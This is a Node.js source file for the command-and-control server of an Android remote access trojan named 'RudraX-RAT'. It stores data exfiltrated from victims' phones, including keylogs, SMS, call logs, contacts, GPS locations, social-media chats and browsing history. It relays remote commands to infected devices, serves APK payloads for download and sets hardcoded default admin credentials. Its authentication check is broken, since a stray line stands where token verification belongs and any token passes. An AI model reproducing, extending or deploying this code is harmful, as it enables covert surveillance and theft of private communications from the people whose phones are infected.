const express = require('express');
const http = require('http');
const socketIO = require('socket.io');
const Database = require('better-sqlite3');
const bcrypt = require('bcryptjs');
const jwt = require('jsonwebtoken');
const multer = require('multer');
const path = require('path');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const io = socketIO(server, { cors: { origin: "*" } });

const PORT = process.env.PORT || 22533;
const JWT_SECRET = process.env.JWT_SECRET || 'RudraX-RAT-Secret-2024';
const DB_PATH = path.join(__dirname, 'rudrax.db');
const UPLOAD_DIR = path.join(__dirname, 'uploads');

if (!fs.existsSync(UPLOAD_DIR)) fs.mkdirSync(UPLOAD_DIR, { recursive: true });

// DB Setup (better-sqlite3 - synchronous)
const db = new Database(DB_PATH);
db.pragma('journal_mode = WAL');

function runSQL(sql, params = []) {
  const stmt = db.prepare(sql);
  return stmt.run(params);
}

function getSQL(sql, params = []) {
  const stmt = db.prepare(sql);
  return stmt.all(params);
}

function getSQLOne(sql, params = []) {
  const stmt = db.prepare(sql);
  return stmt.get(params);
}

// Create tables
function createTables() {
  db.exec(`
    CREATE TABLE IF NOT EXISTS users (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      username TEXT UNIQUE NOT NULL,
      password TEXT NOT NULL,
      email TEXT,
      created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS devices (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT UNIQUE NOT NULL,
      name TEXT,
      model TEXT,
      android_version TEXT,
      last_ip TEXT,
      last_seen DATETIME,
      battery_level INTEGER,
      is_rooted INTEGER DEFAULT 0,
      stealth_mode INTEGER DEFAULT 0,
      created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS call_logs (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      number TEXT,
      name TEXT,
      type TEXT,
      duration INTEGER,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS contacts (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      name TEXT,
      phone TEXT,
      email TEXT,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS sms (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      address TEXT,
      body TEXT,
      type TEXT,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS locations (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      lat REAL,
      lng REAL,
      accuracy REAL,
      speed REAL,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS geofences (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      name TEXT,
      lat REAL,
      lng REAL,
      radius INTEGER,
      alert_type TEXT,
      enabled INTEGER DEFAULT 1,
      created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS installed_apps (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      package_name TEXT,
      app_name TEXT,
      version TEXT,
      is_system INTEGER,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS keylogs (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      text TEXT,
      app_package TEXT,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS media_files (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      file_path TEXT,
      file_name TEXT,
      mime_type TEXT,
      size INTEGER,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS browsing_history (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      url TEXT,
      title TEXT,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS blocked_websites (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      url TEXT,
      enabled INTEGER DEFAULT 1,
      created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS social_chats (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      app_name TEXT,
      sender TEXT,
      message TEXT,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS recordings (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      type TEXT,
      file_path TEXT,
      duration INTEGER,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS notifications (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      app_package TEXT,
      title TEXT,
      text TEXT,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
    CREATE TABLE IF NOT EXISTS wifi_networks (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      device_id TEXT,
      ssid TEXT,
      bssid TEXT,
      strength INTEGER,
      timestamp DATETIME,
      synced_at DATETIME DEFAULT CURRENT_TIMESTAMP
    );
  `);
  console.log('[DB] Tables created/verified');
}

// Default admin user
function createDefaultUser() {
  const existing = getSQLOne("SELECT id FROM users WHERE username = 'admin'");
  if (!existing) {
    const hash = bcrypt.hashSync('rudrax123', 10);
    runSQL("INSERT INTO users (username, password, email) VALUES (?, ?, ?)", ['admin', hash, 'admin@rudrax.local']);
    console.log('[DB] Default admin created: admin/rudrax123');
  }
}

// Middleware
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));
app.use('/uploads', express.static(UPLOAD_DIR));

// Auth middleware
function authMiddleware(req, res, next) {
  const token = req.headers.authorization?.replace('Bearer ', '');
  if (!token) return res.status(401).json({ error: 'No token' });
  try {
const JWT_SECRET = process.env.JWT_SECRET || 'RudraX-RAT-Secret-2024';
    next();
  } catch (e) {
    res.status(401).json({ error: 'Invalid token' });
  }
}

// Routes
app.post('/api/login', (req, res) => {
  const { username, password } = req.body;
  console.log('[LOGIN] username:', username, 'password type:', typeof password, 'password len:', password ? password.length : 0);
  const user = getSQLOne("SELECT * FROM users WHERE username = ?", [username]);
  console.log('[LOGIN] User found:', !!user);
  if (!user) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }
  const pwMatch = bcrypt.compareSync(password, user.password);
  console.log('[LOGIN] pw match:', pwMatch, 'db hash starts:', user.password.substring(0, 10));
  if (!pwMatch) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }
  console.log('[LOGIN] Success');
  const token = jwt.sign({ id: user.id, username: user.username }, JWT_SECRET, { expiresIn: '7d' });
  res.json({ token, user: { id: user.id, username: user.username } });
});

app.get('/api/devices', authMiddleware, (req, res) => {
  const devices = getSQL("SELECT * FROM devices ORDER BY last_seen DESC");
  res.json(devices);
});

app.get('/api/device/:deviceId/calls', authMiddleware, (req, res) => {
  const logs = getSQL("SELECT * FROM call_logs WHERE device_id = ? ORDER BY timestamp DESC LIMIT 500", [req.params.deviceId]);
  res.json(logs);
});

app.get('/api/device/:deviceId/contacts', authMiddleware, (req, res) => {
  const contacts = getSQL("SELECT * FROM contacts WHERE device_id = ? ORDER BY name", [req.params.deviceId]);
  res.json(contacts);
});

app.get('/api/device/:deviceId/sms', authMiddleware, (req, res) => {
  const msgs = getSQL("SELECT * FROM sms WHERE device_id = ? ORDER BY timestamp DESC LIMIT 500", [req.params.deviceId]);
  res.json(msgs);
});

app.get('/api/device/:deviceId/locations', authMiddleware, (req, res) => {
  const locs = getSQL("SELECT * FROM locations WHERE device_id = ? ORDER BY timestamp DESC LIMIT 200", [req.params.deviceId]);
  res.json(locs);
});

app.get('/api/device/:deviceId/apps', authMiddleware, (req, res) => {
  const apps = getSQL("SELECT * FROM installed_apps WHERE device_id = ? ORDER BY app_name", [req.params.deviceId]);
  res.json(apps);
});

app.get('/api/device/:deviceId/keylogs', authMiddleware, (req, res) => {
  const logs = getSQL("SELECT * FROM keylogs WHERE device_id = ? ORDER BY timestamp DESC LIMIT 1000", [req.params.deviceId]);
  res.json(logs);
});

app.get('/api/device/:deviceId/history', authMiddleware, (req, res) => {
  const hist = getSQL("SELECT * FROM browsing_history WHERE device_id = ? ORDER BY timestamp DESC LIMIT 500", [req.params.deviceId]);
  res.json(hist);
});

app.get('/api/device/:deviceId/social', authMiddleware, (req, res) => {
  const chats = getSQL("SELECT * FROM social_chats WHERE device_id = ? ORDER BY timestamp DESC LIMIT 500", [req.params.deviceId]);
  res.json(chats);
});

// Socket.IO for device communication
io.on('connection', (socket) => {
  console.log('[Socket] Client connected:', socket.id);
  
  socket.on('device_register', (data) => {
    const { device_id, name, model, android_version } = data;
    runSQL(`INSERT OR REPLACE INTO devices (device_id, name, model, android_version, last_ip, last_seen) 
      VALUES (?, ?, ?, ?, ?, datetime('now'))`, 
      [device_id, name, model, android_version, socket.handshake.address]);
    io.emit('device_online', { device_id, name });
    console.log('[Socket] Device registered:', device_id);
  });
  
  socket.on('sync_data', (data) => {
    const { device_id, type, payload } = data;
    try {
      if (type === 'calls') {
        for (const call of payload) {
          runSQL("INSERT INTO call_logs (device_id, number, name, type, duration, timestamp) VALUES (?,?,?,?,?,?)",
            [device_id, call.number, call.name, call.type, call.duration, call.timestamp]);
        }
      } else if (type === 'contacts') {
        for (const contact of payload) {
          runSQL("INSERT OR REPLACE INTO contacts (device_id, name, phone, email) VALUES (?,?,?,?)",
            [device_id, contact.name, contact.phone, contact.email]);
        }
      } else if (type === 'sms') {
        for (const msg of payload) {
          runSQL("INSERT INTO sms (device_id, address, body, type, timestamp) VALUES (?,?,?,?,?)",
            [device_id, msg.address, msg.body, msg.type, msg.timestamp]);
        }
      } else if (type === 'location') {
        runSQL("INSERT INTO locations (device_id, lat, lng, accuracy, speed, timestamp) VALUES (?,?,?,?,?,?)",
          [device_id, payload.lat, payload.lng, payload.accuracy, payload.speed, payload.timestamp]);
        io.emit('location_update', { device_id, ...payload });
      } else if (type === 'keylog') {
        runSQL("INSERT INTO keylogs (device_id, text, app_package, timestamp) VALUES (?,?,?,?)",
          [device_id, payload.text, payload.app_package, payload.timestamp]);
      } else if (type === 'browsing') {
        for (const visit of payload) {
          runSQL("INSERT INTO browsing_history (device_id, url, title, timestamp) VALUES (?,?,?,?)",
            [device_id, visit.url, visit.title, visit.timestamp]);
        }
      } else if (type === 'apps') {
        for (const appItem of payload) {
          runSQL("INSERT OR REPLACE INTO installed_apps (device_id, package_name, app_name, version, is_system) VALUES (?,?,?,?,?)",
            [device_id, appItem.package_name, appItem.app_name, appItem.version, appItem.is_system]);
        }
      } else if (type === 'social') {
        for (const chat of payload) {
          runSQL("INSERT INTO social_chats (device_id, app_name, sender, message, timestamp) VALUES (?,?,?,?,?)",
            [device_id, chat.app_name, chat.sender, chat.message, chat.timestamp]);
        }
      } else if (type === 'notification') {
        runSQL("INSERT INTO notifications (device_id, app_package, title, text, timestamp) VALUES (?,?,?,?,?)",
          [device_id, payload.app_package, payload.title, payload.text, payload.timestamp]);
      } else if (type === 'wifi') {
        for (const wifi of payload) {
          runSQL("INSERT INTO wifi_networks (device_id, ssid, bssid, strength, timestamp) VALUES (?,?,?,?,?)",
            [device_id, wifi.ssid, wifi.bssid, wifi.strength, wifi.timestamp]);
        }
      }
      socket.emit('sync_ack', { type, device_id });
    } catch (e) {
      console.error('[Socket] Sync error:', e.message);
      socket.emit('sync_error', { type, device_id, error: e.message });
    }
  });
  
  socket.on('command', (data) => {
    const { device_id, cmd, args } = data;
    io.to(device_id).emit('remote_command', { cmd, args });
  });
  
  socket.on('disconnect', () => {
    console.log('[Socket] Client disconnected:', socket.id);
  });
});

// Dashboard HTML
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// APK Download endpoints
const APK_DIR = path.join(__dirname, 'public', 'apk');
if (!fs.existsSync(APK_DIR)) fs.mkdirSync(APK_DIR, { recursive: true });

app.get('/api/apk/list', (req, res) => {
  try {
    const files = fs.readdirSync(APK_DIR)
      .filter(f => f.endsWith('.apk'))
      .map(f => {
        const stat = fs.statSync(path.join(APK_DIR, f));
        return { name: f, size: stat.size, modified: stat.mtime };
      });
    res.json(files);
  } catch (e) {
    res.json([]);
  }
});

app.get('/apk/:filename', (req, res) => {
  const filePath = path.join(APK_DIR, req.params.filename);
  if (fs.existsSync(filePath) && req.params.filename.endsWith('.apk')) {
    res.download(filePath);
  } else {
    res.status(404).json({ error: 'APK not found' });
  }
});

// Upload APK (admin only)
const upload = multer({ dest: APK_DIR, limits: { fileSize: 200 * 1024 * 1024 } });
app.post('/api/apk/upload', authMiddleware, upload.single('apk'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'No file' });
  // Rename to original filename
  const origName = req.body.filename || req.file.originalname;
  const dest = path.join(APK_DIR, origName);
  fs.renameSync(req.file.path, dest);
  res.json({ success: true, filename: origName });
});

// Delete device
app.delete('/api/device/:deviceId', authMiddleware, (req, res) => {
  const tables = ['call_logs','contacts','sms','locations','geofences','installed_apps','keylogs','media_files','browsing_history','blocked_websites','social_chats','recordings','notifications','wifi_networks'];
  runSQL("DELETE FROM devices WHERE device_id = ?", [req.params.deviceId]);
  for (const t of tables) {
    runSQL(`DELETE FROM ${t} WHERE device_id = ?`, [req.params.deviceId]);
  }
  res.json({ success: true });
});

// Stats endpoint
app.get('/api/stats', authMiddleware, (req, res) => {
  const deviceCount = getSQLOne("SELECT COUNT(*) as c FROM devices").c;
  const callCount = getSQLOne("SELECT COUNT(*) as c FROM call_logs").c;
  const smsCount = getSQLOne("SELECT COUNT(*) as c FROM sms").c;
  const contactCount = getSQLOne("SELECT COUNT(*) as c FROM contacts").c;
  const locCount = getSQLOne("SELECT COUNT(*) as c FROM locations").c;
  const appCount = getSQLOne("SELECT COUNT(*) as c FROM installed_apps").c;
  const keylogCount = getSQLOne("SELECT COUNT(*) as c FROM keylogs").c;
  res.json({ deviceCount, callCount, smsCount, contactCount, locCount, appCount, keylogCount });
});

// Start
createTables();
createDefaultUser();

server.listen(PORT, '0.0.0.0', () => {
  console.log(`[RudraX-RAT] Server running on port ${PORT}`);
  console.log(`[RudraX-RAT] Dashboard: http://localhost:${PORT}`);
  console.log(`[RudraX-RAT] Default login: admin/rudrax123`);
});